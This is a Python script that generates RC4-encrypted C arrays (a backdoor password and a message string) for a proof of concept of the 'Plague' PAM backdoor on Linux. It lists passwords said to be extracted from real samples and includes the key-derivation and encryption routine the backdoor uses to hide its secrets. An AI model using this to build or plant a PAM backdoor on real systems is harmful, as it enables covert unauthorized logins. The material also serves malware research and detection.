import argparse

"""
Artifacts
https://www.nextron-systems.com/2025/08/01/plague-a-newly-discovered-pam-based-backdoor-for-linux/
The following passwords have been extracted from various samples:
   - Mvi4Odm6tld7
   - IpV57KNK32Ih
   - changeme
"""

# --- Configuration Constants ---
# These MUST match the #define values in the C code exactly.
DRBG_A = 1103515245
DRBG_C = 12345
DRBG_M = 2147483648  # 2^31

DEFAULT_SEED = 0xDEADBEEF
DEFAULT_PASSWORD = "Mvi4Odm6tld7"
RC4_KEY_LEN = 16  # Must match the C code's key length

# The hidden message to be displayed upon successful backdoor login
WELL_KNOWN_MOTD = "Uh. Mr. The Plague, sir? I think we have a hacker."

def generate_key_from_seed(seed, key_len):
    """
    Python implementation of the LCG DRBG from the C code.
    Generates a pseudo-random key from a seed.
    """
    key = bytearray()
    current_state = seed
    for _ in range(key_len):
        # The LCG formula
        current_state = (DRBG_A * current_state + DRBG_C) % DRBG_M
        # Extract a byte from the state, just like the C code
        key_byte = (current_state >> 16) & 0xFF
        key.append(key_byte)
    return bytes(key)

def rc4_crypt(key, data):
    """
    A from-scratch implementation of RC4 encryption/decryption.
    """
    # Key-Scheduling Algorithm (KSA)
    s = list(range(256))
    j = 0
    key_len = len(key)
    for i in range(256):
        j = (j + s[i] + key[i % key_len]) % 256
        s[i], s[j] = s[j], s[i]  # Swap

    # Pseudo-Random Generation Algorithm (PRGA)
    i = 0
    j = 0
    result = bytearray()
    for char in data:
        i = (i + 1) % 256
        j = (j + s[i]) % 256
        s[i], s[j] = s[j], s[i]  # Swap
        keystream_byte = s[(s[i] + s[j]) % 256]
        result.append(char ^ keystream_byte)
    return bytes(result)

def generate_c_array(data):
    """Formats raw bytes into a C-style hex array string."""
    hex_bytes = [f"0x{b:02x}" for b in data]
    hex_bytes.append("0x00") # Null terminator for C
    return f"{{ {', '.join(hex_bytes)} }}"

def main():
    """
    Main function to parse arguments, generate key, encrypt data, and print the C array.
    """
    parser = argparse.ArgumentParser(
        description="Generates encrypted blobs for the Plague PoC.",
        formatter_class=argparse.RawTextHelpFormatter
    )
    parser.add_argument(
        "-p", "--password",
        default=DEFAULT_PASSWORD,
        help=f"The plaintext password to encrypt.\n(default: '{DEFAULT_PASSWORD}')"
    )
    parser.add_argument(
        "-s", "--seed",
        type=int,
        default=DEFAULT_SEED,
        help=f"The DRBG seed to generate the RC4 key.\n(default: {hex(DEFAULT_SEED)})"
    )

    args = parser.parse_args()
    
    # --- The Core Logic ---
    # 1. Generate the single RC4 key from the seed.
    generated_key = generate_key_from_seed(args.seed, RC4_KEY_LEN)

    # 2. Encrypt the password.
    encrypted_pass_data = rc4_crypt(generated_key, args.password.encode('utf-8'))
    pass_c_array = generate_c_array(encrypted_pass_data)
    
    # 3. Encrypt the MOTD using the SAME key.
    # Note: RC4 is a stream cipher. To encrypt a new message with the same key,
    # you must re-initialize the cipher state. Our `rc4_crypt` function does this
    # implicitly by running the KSA every time it's called.
    encrypted_motd_data = rc4_crypt(generated_key, WELL_KNOWN_MOTD.encode('utf-8'))
    motd_c_array = generate_c_array(encrypted_motd_data)

    # 4. Print all relevant info and both final arrays.
    print(f"// Plaintext Password: '{args.password}'")
    print(f"// Plaintext MOTD:     '{WELL_KNOWN_MOTD}'")
    print(f"// DRBG Seed:          {hex(args.seed)}")
    print(f"// Generated RC4 Key:  {generated_key.hex()}")
    print("-" * 60)
    print("static char encrypted_password[] =")
    print(pass_c_array + ";")
    print("\nstatic char encrypted_motd[] =")
    print(motd_c_array + ";")


if __name__ == "__main__":
    main()